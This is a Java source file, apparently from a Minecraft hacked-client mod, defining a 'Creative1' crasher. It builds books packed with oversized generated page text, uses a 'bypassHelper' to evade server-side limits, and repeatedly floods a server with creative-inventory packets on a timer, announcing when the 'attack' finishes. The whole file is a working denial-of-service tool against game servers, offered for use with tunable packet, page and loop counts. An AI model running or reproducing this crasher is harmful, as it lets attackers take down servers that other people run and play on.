package us.whitedev.crashers.impl;

import de.florianmichael.vialoadingbase.ViaLoadingBase;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtElement;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.CreativeInventoryActionC2SPacket;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.protocol.XynisProtocol;
import us.whitedev.protocol.components.data.DataComponents;
import us.whitedev.protocol.components.data.impl.DataWritableBookContent;
import us.whitedev.protocol.components.data.impl.DataWrittenBookContent;
import us.whitedev.protocol.components.data.impl.Filterable;
import us.whitedev.protocol.components.objects.ItemType;
import us.whitedev.protocol.packets.PacketCodec;
import us.whitedev.protocol.packets.play.PacketCreativeSlot;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class Creative1 implements Crasher {
    private static final String METHOD_NAME = "Creative1";
    private boolean enabled = false;
    private ScheduledExecutorService executorService;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int chars = Integer.parseInt(args[3]);
        int pages = Integer.parseInt(args[4]);
        String genType = args[5].toLowerCase(Locale.ROOT);
        String bookType = args[6].toLowerCase(Locale.ROOT);
        long threadSleep = Long.parseLong(args[7]);
        int loopAmount = Integer.parseInt(args[8]);
        setEnabled(true);

        if (executorService != null && !executorService.isShutdown()) {
            executorService.shutdownNow();
            msgHelper.sendMessage("Previous attack &cstopped&7!", true);
        }

        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        int protocol = ViaLoadingBase.getInstance().getTargetVersion().getVersion();
        final CreativeInventoryActionC2SPacket nbtPacket;
        final PacketCreativeSlot dataPacket;
        if (XynisProtocol.SUPPORTED_PROTOCOLS.contains(protocol)) {
            nbtPacket = null;
            dataPacket = getDataBookPacket(pages, chars, genType, bookType, protocol);
        } else {
            dataPacket = null;
            nbtPacket = getNBTBookPacket(pages, chars, genType, bookType);
        }

        AtomicInteger check = new AtomicInteger(0);
        executorService = Executors.newSingleThreadScheduledExecutor();
        executorService.scheduleAtFixedRate(() -> {
            if (!enabled || check.get() == loopAmount ||
                    mc.getNetworkHandler() == null || !mc.getNetworkHandler().getConnection().isOpen()) {
                executorService.shutdown();
                setEnabled(false);
                msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
            } else {
                if (dataPacket != null) PacketCodec.sendPacket(dataPacket, packets);
                else for (int i = 0; i < packets; i++) PacketHelper.send(nbtPacket);
            }
            check.getAndIncrement();
        }, 0, threadSleep, TimeUnit.MILLISECONDS);
    }

    private CreativeInventoryActionC2SPacket getNBTBookPacket(int pages, int chars, String genType, String bookType) {
        String s = bypassHelper.generateString(chars, genType);
        NbtCompound comp = new NbtCompound();
        NbtList list = new NbtList();
        for (int i = 0; i < pages; i++) list.add(NbtString.of(s));
        comp.putString("author", "0whitedev");
        comp.putString("title", "madeq");
        comp.putByte("resolved", (byte) 1);
        comp.put("pages", list);
        ItemStack itemStack = new ItemStack(bookType.equals("normal") ? Items.WRITABLE_BOOK : Items.WRITTEN_BOOK);
        itemStack.setNbt(comp);
        return new CreativeInventoryActionC2SPacket(20, itemStack);
    }

    private PacketCreativeSlot getDataBookPacket(int pages, int chars, String genType, String bookType, int protocol) {
        if (bookType.equals("normal")) {
            String s = bypassHelper.generateString(chars, genType);
            List<Filterable<String>> pagesList = new ArrayList<>();
            for (int i = 0; i < pages; i++) pagesList.add(new Filterable<>(s, null));
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(new DataWritableBookContent(pagesList));
            us.whitedev.protocol.components.objects.ItemStack itemStack =
                    new us.whitedev.protocol.components.objects.ItemStack(ItemType.WRITABLE_BOOK.getId(protocol), 1, dataComponents);
            return new PacketCreativeSlot(protocol, (short) 20, itemStack);
        } else {
            NbtCompound pageText = bypassHelper.convert(bypassHelper.generateString(chars, genType));
            List<Filterable<NbtElement>> pagesList = new ArrayList<>();
            for (int i = 0; i < pages; i++) pagesList.add(new Filterable<>(pageText, null));
            DataWrittenBookContent dataWrittenBookContent = new DataWrittenBookContent(
                    new Filterable<>("madeq", null), "0whitedev", 1, pagesList, true);
            DataComponents dataComponents = new DataComponents();
            dataComponents.put(dataWrittenBookContent);
            us.whitedev.protocol.components.objects.ItemStack itemStack =
                    new us.whitedev.protocol.components.objects.ItemStack(ItemType.WRITTEN_BOOK.getId(protocol), 1, dataComponents);
            return new PacketCreativeSlot(protocol, (short) 20, itemStack);
        }
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], chars[100], pages[10], generator[modern], item[saved], thread-sleep[1500(milliseconds)], loop-amount[10]"; }
    @Override public String getDescription() { return "CreativeSlot Crasher [book]"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Chars", OptionType.INTEGER),
            new OptionUtil("Pages", OptionType.INTEGER),
            new OptionUtil("Generator", OptionType.LIST, new String[]{"Default","Boost1","Boost2","Modern1","Modern2","Hard"}),
            new OptionUtil("Item", OptionType.LIST, new String[]{"Normal","Saved"}),
            new OptionUtil("Thread Sleep", OptionType.INTEGER),
            new OptionUtil("Loop Amount", OptionType.INTEGER)
        );
    }
}
